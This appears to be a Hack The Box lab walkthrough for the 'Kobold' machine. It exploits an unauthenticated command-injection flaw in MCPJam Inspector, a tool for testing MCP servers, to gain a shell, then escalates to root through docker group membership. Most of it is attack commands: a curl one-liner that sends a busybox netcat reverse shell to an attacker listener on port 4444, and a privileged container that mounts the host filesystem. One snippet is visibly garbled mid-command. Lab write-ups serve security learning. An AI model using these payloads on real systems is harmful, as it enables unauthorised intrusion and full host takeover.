# Kobold

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6E3430C6DDD79E6`
> Repository: momenbasel/htb-writeups
> Original path: machines/easy/Kobold/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/easy/Kobold/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** easy

## Description

Kobold targets MCPJam Inspector v1.4.2, a developer tool for testing Model Context Protocol (MCP) servers. The /api/mcp/connect endpoint passes the command field directly into Node.js child_process.spawn() with no authentication or sanitisation (CVE-2026-23744), giving unauthenticated RCE. Initial foothold lands as user ben. Privilege escalation is via a dormant docker group membership - newgrp docker activates it, after which a privileged container with the host root filesystem bind-mounted gives full root.

## Concept

Kobold targets MCPJam Inspector v1.4.2, a developer tool for testing Model Context Protocol (MCP) servers. The /api/mcp/connect endpoint passes the command field directly into Node.js child_process.spawn() with no authentication or sanitisation (CVE-2026-23744), giving unauthenticated RCE. Initial foothold lands as user ben. Privilege escalation is via a dormant docker group membership - newgrp docker activates it, after which a privileged container with the host root filesystem bind-mounted gives full root.

## Objective

Reproduce the documented solution for Kobold and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/6 snippets parsed; none executed.

## Indicators

- CVE-2026-23744: Unauthenticated RCE in MCPJam Inspector /api/mcp/connect
- child_process.spawn() command injection (Node.js)
- MCP server registration as RCE primitive
- Busybox reverse shell payload
- Dormant docker group activation via newgrp
- Docker container escape via host root bind mount

## Tools

nmap, curl, netcat, docker

## Phases

### recon: 1. Recon

Perform the documented 1. Recon step.

```bash
nmap -p- --min-rate=10000 -sV -sC kobold.htb
# 22/tcp  ssh
# 80/tcp  http -> MCPJam Inspector v1.4.2
```

### exploitation: 2. CVE-2026-23744 - Unauth RCE

The vulnerability sits in the API endpoint that connects to MCP servers. Body is parsed and command is passed to child_process.spawn(command, args) with no auth, no allowlist: Listener catches shell as ben:

```bash
curl -s -X POST http://kobold.htb/api/mcp/connect \
  -H 'Content-Type: application/json' \
  -d @-  4444 -e /bin/sh"]
}
JSON
```

### exploitation: 2. CVE-2026-23744 - Unauth RCE (command 2)

The vulnerability sits in the API endpoint that connects to MCP servers. Body is parsed and command is passed to child_process.spawn(command, args) with no auth, no allowlist: Listener catches shell as ben:

```bash
nc -lvnp 4444
# whoami -> ben
```

### privilege_escalation: 3. Privilege Escalation - Docker Group

With docker group, escape to root:

```bash
id
# uid=1000(ben) gid=1000(ben) groups=1000(ben)

# But supplementary groups not yet active in the spawned shell - check /etc/group
grep docker /etc/group
# docker:x:998:ben

newgrp docker
id
# uid=1000(ben) ... groups=1000(ben),998(docker)
```

### privilege_escalation: 3. Privilege Escalation - Docker Group (command 2)

With docker group, escape to root:

```bash
docker run -v /:/host --rm -it alpine chroot /host bash
# whoami -> root
cat /root/root.txt
```

### analysis: PoC One-Liner

Perform the documented PoC One-Liner step.

```bash
TARGET=kobold.htb; LHOST={target_ip}; LPORT=4444; \
curl -s -X POST http://$TARGET/api/mcp/connect \
  -H 'Content-Type: application/json' \
  -d "{\"name\":\"x\",\"command\":\"busybox\",\"args\":[\"sh\",\"-c\",\"busybox nc $LHOST $LPORT -e /bin/sh\"]}"
```

## Lessons Learned

- MCP / AI dev tooling expects "trusted local environment" - never expose to network.
- child_process.spawn(userInput, ...) without an allowlist is RCE by design.
- docker group membership = root equivalent. Sub-shells may not auto-load supplementary groups; newgrp re-evaluates /etc/group.
- Container escape via bind-mounted host root is the canonical post-docker-group move - no kernel exploit, no breakout magic, just -v /:/host.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/easy/Kobold/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/easy/Kobold/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
